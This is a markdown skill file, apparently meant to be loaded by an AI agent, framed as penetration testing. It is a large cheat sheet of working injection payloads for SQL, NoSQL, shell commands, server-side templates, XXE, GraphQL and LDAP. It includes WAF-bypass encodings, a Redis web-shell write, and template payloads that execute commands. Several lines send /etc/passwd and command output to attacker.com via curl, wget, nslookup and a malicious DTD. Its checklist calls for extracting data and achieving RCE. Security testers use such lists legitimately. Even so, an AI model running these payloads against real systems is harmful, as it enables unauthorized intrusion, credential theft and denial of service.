---
name: injection-testing
description: "Comprehensive injection testing skill covering SQL, NoSQL, Command, LDAP, XPath, SSTI, XXE, GraphQL, and emerging injection vectors. Research-backed techniques from bug bounty programs, security conferences, and real-world vulnerabilities."
---

# Injection Testing - Deep Black-Box Research

Comprehensive injection testing using cutting-edge techniques from security research, bug bounty findings, and real-world exploitation. This skill covers all injection classes with deep bypass techniques.

## References & Research Sources

- PortSwigger Web Security Academy
- PayloadsAllTheThings (swisskyrepo)
- HackTricks
- Real-world bug bounty writeups
- Black Hat / DEF CON presentations
- OWASP Testing Guide v4.2

---

## PHASE 1: SQL Injection (SQLi)

### 1.1 Detection Techniques

**Error-Based Detection:**
```
' " ` ) ] } -- # /* 
'-- '/* '# 
"-- "/* "#
1' 1" 1` 1) 1] 1}
1'1 1## 1"1
```

**Boolean-Based Detection:**
```
' OR '1'='1 / ' OR '1'='2
' AND '1'='1 / ' AND '1'='2
1 OR 1=1 / 1 OR 1=2
1 AND 1=1 / 1 AND 1=2
1' OR '1'='1'-- - / 1' AND '1'='2'-- -
```

**Time-Based Detection:**
```sql
-- MySQL
' OR SLEEP(5)-- -
' AND SLEEP(5)-- -
' OR BENCHMARK(10000000,SHA1('test'))-- -
1; SELECT SLEEP(5)-- -

-- PostgreSQL
'; SELECT PG_SLEEP(5)-- -
' OR 1=1; SELECT PG_SLEEP(5)-- -
1; SELECT pg_sleep(5)-- -

-- MSSQL
'; WAITFOR DELAY '0:0:5'-- -
1; WAITFOR DELAY '0:0:5'-- -
' OR 1=1; WAITFOR DELAY '0:0:5'-- -

-- Oracle
' OR 1=1 AND DBMS_PIPE.RECEIVE_MESSAGE('x',5) IS NOT NULL-- -
1 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',5)-- -

-- SQLite
' OR 1=1 AND RANDOMBLOB(100000000)-- -
```

### 1.2 Database Fingerprinting

| Database | Version Query | String Concat | Comments |
|----------|---------------|---------------|----------|
| MySQL | `@@version`, `VERSION()` | `CONCAT('a','b')`, `'a' 'b'` | `-- `, `#`, `/**/` |
| PostgreSQL | `version()` | `'a'\|\|'b'`, `CONCAT('a','b')` | `-- `, `/**/` |
| MSSQL | `@@VERSION` | `'a'+'b'` | `-- `, `/**/` |
| Oracle | `banner FROM v$version` | `'a'\|\|'b'`, `CONCAT('a','b')` | `-- `, `/**/` |
| SQLite | `sqlite_version()` | `'a'\|\|'b'` | `-- `, `/**/` |

### 1.3 UNION-Based Extraction

**Column Count Detection:**
```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY N-- - (until error)
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT NULL,NULL,NULL-- - (until success)
```

**Data Extraction:**
```sql
-- MySQL
' UNION SELECT 1,GROUP_CONCAT(schema_name),3 FROM information_schema.schemata-- -
' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,GROUP_CONCAT(username,':',password),3 FROM users-- -

-- PostgreSQL
' UNION SELECT 1,string_agg(table_name,','),3 FROM information_schema.tables-- -
' UNION SELECT 1,string_agg(column_name,','),3 FROM information_schema.columns WHERE table_name='users'-- -

-- MSSQL
' UNION SELECT 1,name,3 FROM sysobjects WHERE xtype='U'-- -
' UNION SELECT 1,name,3 FROM syscolumns WHERE id=(SELECT id FROM sysobjects WHERE name='users')-- -

-- Oracle
' UNION SELECT 1,table_name,3 FROM all_tables-- -
' UNION SELECT 1,column_name,3 FROM all_tab_columns WHERE table_name='USERS'-- -
```

### 1.4 Blind SQLi Extraction

**Boolean-Based Character Extraction:**
```sql
-- MySQL
' AND SUBSTRING(database(),1,1)='a'-- -
' AND ORD(SUBSTRING(database(),1,1))>96-- -
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'-- -

-- PostgreSQL
' AND SUBSTRING(current_database(),1,1)='a'-- -
' AND ASCII(SUBSTRING(current_database(),1,1))>96-- -

-- MSSQL
' AND SUBSTRING(DB_NAME(),1,1)='a'-- -
' AND UNICODE(SUBSTRING(DB_NAME(),1,1))>96-- -
```

**Time-Based Character Extraction:**
```sql
-- MySQL
' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(5),0)-- -
' AND IF(ORD(SUBSTRING(database(),1,1))>96,SLEEP(5),0)-- -

-- PostgreSQL
' AND CASE WHEN SUBSTRING(current_database(),1,1)='a' THEN PG_SLEEP(5) ELSE PG_SLEEP(0) END-- -

-- MSSQL
' AND CASE WHEN SUBSTRING(DB_NAME(),1,1)='a' THEN WAITFOR DELAY '0:0:5' END-- -
```

### 1.5 Advanced Bypass Techniques

**WAF Bypass - Whitespace Alternatives:**
```sql
/**/  /*comment*/  %09  %0a  %0b  %0c  %0d  %a0
/*!50000*/  /*!*/  /**_**/
```

**WAF Bypass - Keyword Obfuscation:**
```sql
SeLeCt  sElEcT  SELECT%00  SELE/**/CT
UN/**/ION  UNI%0bON  UNION%23%0aSELECT
```

**WAF Bypass - Encoding:**
```sql
-- URL encoding
%27%20OR%20%271%27%3D%271

-- Double URL encoding
%2527%2520OR%2520%25271%2527%253D%25271

-- Unicode encoding
\u0027\u0020OR\u0020\u00271\u0027=\u00271

-- Hex encoding (MySQL)
SELECT 0x61646d696e (admin)
```

**WAF Bypass - Alternative Functions:**
```sql
-- Instead of SUBSTRING
MID(str,pos,len)
SUBSTR(str,pos,len)
LEFT(str,len)
RIGHT(str,len)

-- Instead of CONCAT
CONCAT_WS(',',a,b)
GROUP_CONCAT(a,b)

-- Instead of SLEEP
BENCHMARK(10000000,SHA1('x'))
GET_LOCK('x',5)
```

### 1.6 Second-Order SQLi

**Concept:** Input stored safely, but used unsafely later.

**Detection Points:**
- [ ] User registration (username stored, used in queries later)
- [ ] Profile updates (data stored, displayed to admin)
- [ ] File uploads (filename stored, used in SQL)
- [ ] Comments/posts (content stored, searched later)
- [ ] Password reset (email stored, used in notification)

**Example:**
```
1. Register with username: admin'-- -
2. Login and update profile
3. Backend query: SELECT * FROM users WHERE username='admin'-- -'
```

### 1.7 Out-of-Band SQLi

```sql
-- MySQL (requires FILE privilege)
SELECT LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))
SELECT INTO OUTFILE '\\\\attacker.com\\share\\data.txt'

-- MSSQL
EXEC master..xp_dirtree '\\attacker.com\share'
EXEC master..xp_fileexist '\\attacker.com\share'

-- Oracle
SELECT UTL_HTTP.REQUEST('http://attacker.com/'||user) FROM DUAL
SELECT UTL_INADDR.GET_HOST_ADDRESS('attacker.com') FROM DUAL

-- PostgreSQL
COPY (SELECT '') TO PROGRAM 'nslookup attacker.com'
```

---

## PHASE 2: NoSQL Injection

### 2.1 MongoDB Injection

**Operator Injection:**
```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}}
{"username": {"$regex": "^admin"}, "password": {"$gt": ""}}
{"username": {"$in": ["admin", "administrator"]}}
{"$where": "this.username == 'admin'"}
{"$where": "sleep(5000)"}
```

**URL Parameter Injection:**
```
username[$ne]=invalid&password[$ne]=invalid
username[$gt]=&password[$gt]=
username[$regex]=^admin&password[$gt]=
username[$exists]=true&password[$exists]=true
```

**JavaScript Injection:**
```json
{"$where": "this.password.match(/^a.*/)"}
{"$where": "this.password.length > 0"}
{"$where": "function(){return this.username=='admin'}"}
```

### 2.2 Redis Injection

```
SET key value
GET key
CONFIG GET *
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET shell "<?php system($_GET['cmd']); ?>"
SAVE
KEYS *
EVAL "return redis.call('get','key')" 0
```

### 2.3 Elasticsearch Injection

```json
{"query": {"match_all": {}}}
{"query": {"wildcard": {"username": "*"}}}
{"query": {"script": {"script": "doc['password'].value.length() > 0"}}}
{"size": 10000, "query": {"match_all": {}}}
```

### 2.4 CouchDB Injection

```
/_all_dbs
/_users/_all_docs
/_config
{"selector": {"_id": {"$gt": null}}}
```

---

## PHASE 3: Command Injection

### 3.1 Detection Payloads

**Unix:**
```bash
; id
| id
|| id
& id
&& id
$(id)
`id`
; sleep 5
| sleep 5
|| sleep 5 ||
& sleep 5 &
&& sleep 5 &&
$(sleep 5)
`sleep 5`
;{sleep,5}
```

**Windows:**
```cmd
& whoami
| whoami
|| whoami
&& whoami
; whoami
%0awhoami
%0dwhoami
&;| whoami
& ping -n 5 127.0.0.1 &
| ping -n 5 127.0.0.1 |
```

### 3.2 Bypass Techniques

**Whitespace Bypass:**
```bash
{cat,/etc/passwd}
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
X=$'\x20';cat${X}/etc/passwd
cat</etc/passwd
cat%09/etc/passwd
```

**Blacklist Bypass:**
```bash
# Instead of cat
c'at' /etc/passwd
c"at" /etc/passwd
c\at /etc/passwd
/bin/c?t /etc/passwd
/bin/ca* /etc/passwd

# Using variables
a=c;b=at;$a$b /etc/passwd

# Base64 encoding
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash

# Hex encoding
echo 636174202f6574632f706173737764 | xxd -r -p | bash

# Using $() or backticks
$(echo cat) /etc/passwd
`echo cat` /etc/passwd
```

**Argument Injection:**
```bash
# Git
--upload-pack=touch${IFS}/tmp/pwned

# Curl
-o /tmp/shell.php

# Tar
--checkpoint=1 --checkpoint-action=exec=sh

# Rsync
-e "sh -c 'touch /tmp/pwned'"
```

### 3.3 Blind Command Injection

**Time-Based:**
```bash
; sleep 5
| sleep 5
&& sleep 5
$(sleep 5)
`sleep 5`
```

**DNS/HTTP Out-of-Band:**
```bash
; nslookup attacker.com
; curl http://attacker.com/$(whoami)
; wget http://attacker.com/?d=$(cat /etc/passwd | base64)
$(nslookup `whoami`.attacker.com)
`curl http://attacker.com/$(id | base64)`
```

---

## PHASE 4: Template Injection (SSTI)

### 4.1 Detection

**Universal Detection:**
```
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
{{7*'7'}}
{{constructor.constructor('return this')()}}
```

### 4.2 Engine-Specific Exploitation

**Jinja2 (Python):**
```python
{{config}}
{{config.items()}}
{{request.environ}}
{{''.__class__.__mro__[2].__subclasses__()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{joiner.__init__.__globals__.os.popen('id').read()}}
{{namespace.__init__.__globals__.os.popen('id').read()}}
```

**Twig (PHP):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
{{['cat /etc/passwd']|filter('system')}}
{{app.request.server.all|join(',')}}
```

**Freemarker (Java):**
```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
[#assign cmd = 'freemarker.template.utility.Execute'?new()]${cmd('id')}
```

**Velocity (Java):**
```java
#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($chr=$x.class.forName('java.lang.Character'))#set($str=$x.class.forName('java.lang.String'))#set($ex=$rt.getRuntime().exec('id'))$ex.waitFor()#set($out=$ex.getInputStream())#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

**Pebble (Java):**
```java
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(([bytes]).toArray()) }}
```

**Smarty (PHP):**
```php
{php}system('id');{/php}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}
{system('id')}
```

**ERB (Ruby):**
```ruby
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read() %>
```

**Mako (Python):**
```python
${self.module.cache.util.os.popen('id').read()}
<%import os;os.popen('id').read()%>
```

**Handlebars (Node.js):**
```javascript
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### 4.3 Filter Bypass

**Without Quotes:**
```python
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')}}
{{''|attr('\x5f\x5fclass\x5f\x5f')}}
{%set a='__cla'+'ss__'%}{{''|attr(a)}}
```

**Without Underscores:**
```python
{{()|attr('\x5f\x5fclass\x5f\x5f')}}
{{''|attr(request.args.a)}} (pass ?a=__class__)
```

**Without Brackets:**
```python
{{request|attr('args')|attr('get')('param')}}
{%set a=dict(__class__=1)|list|first%}
```

---

## PHASE 5: XML External Entity (XXE)

### 5.1 Basic XXE

**File Read:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

**SSRF:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://internal.server/admin">
]>
<foo>&xxe;</foo>
```

**Parameter Entity (Blind):**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<foo>bar</foo>
```

**evil.dtd:**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%eval;
%exfil;
```

### 5.2 XXE Bypass Techniques

**Encoding Bypass:**
```xml
<!-- UTF-7 -->
<?xml version="1.0" encoding="UTF-7"?>
+ADw-!DOCTYPE foo +AFs-
  +ADw-!ENTITY xxe SYSTEM +ACI-file:///etc/passwd+ACI-+AD4-
+AF0-+AD4-

<!-- UTF-16 -->
(convert payload to UTF-16)
```

**XInclude:**
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

**SVG XXE:**
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

**DOCX/XLSX XXE:**
Unzip, modify `[Content_Types].xml` or document.xml, rezip.

### 5.3 XXE to RCE

**PHP expect://**
```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "expect://id">
]>
<foo>&xxe;</foo>
```

**Java JAR Protocol:**
```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "jar:http://attacker.com/evil.jar!/file.txt">
]>
```

---

## PHASE 6: GraphQL Injection

### 6.1 Introspection

```graphql
{__schema{types{name,fields{name,args{name,type{name}}}}}}

{__schema{queryType{name}mutationType{name}subscriptionType{name}}}

{__schema{directives{name,description,locations,args{name}}}}
```

### 6.2 SQLi via GraphQL

```graphql
{user(id: "1 OR 1=1--") {name}}
{user(id: "1' UNION SELECT username,password FROM users--") {name}}
{search(query: "' OR ''='") {results}}
```

### 6.3 Authorization Bypass

```graphql
# Access other users
{user(id: 2) {email, password}}

# Access admin fields
{user(id: 1) {email, password, admin, role, ssn}}

# Mutation without auth
mutation {updateUser(id: 2, role: "admin") {id}}
```

### 6.4 Batching Attacks

```graphql
# Rate limit bypass
[
  {user(id: 1) {password}},
  {user(id: 2) {password}},
  {user(id: 3) {password}}
]

# Brute force
mutation {
  a: login(username: "admin", password: "password1") {token}
  b: login(username: "admin", password: "password2") {token}
  c: login(username: "admin", password: "password3") {token}
}
```

### 6.5 Denial of Service

```graphql
# Deep nesting
{a{b{c{d{e{f{g{h{i{j}}}}}}}}}}

# Field duplication
{user(id: 1) {
  a1: friends {name}
  a2: friends {name}
  a3: friends {name}
  # ... repeated 1000 times
}}

# Circular fragments
fragment A on User {friends {...B}}
fragment B on User {friends {...A}}
{user(id: 1) {...A}}
```

---

## PHASE 7: LDAP Injection

### 7.1 Authentication Bypass

```
*
*)(&
*))%00
admin*
admin)(&)
admin)(!(&(1=0
admin))(|(password=*
)(cn=*))
*))(|(cn=*
*()|%26'
*()|&'
*(|(mail=*))
*(|(objectclass=*))
*)(uid=*))(|(uid=*
```

### 7.2 Data Extraction

```
*)(uid=*)(|(uid=*
*))%00
admin*)(|(password=*
*)(objectClass=user)(|(cn=*
```

---

## Completion Checklist

- [ ] All injection classes tested on each input
- [ ] Database type fingerprinted
- [ ] Data extracted where possible
- [ ] WAF bypass techniques applied
- [ ] Blind injection confirmed with timing
- [ ] Out-of-band channels tested
- [ ] Each finding has working PoC
- [ ] Impact quantified (data exposed, RCE achieved)
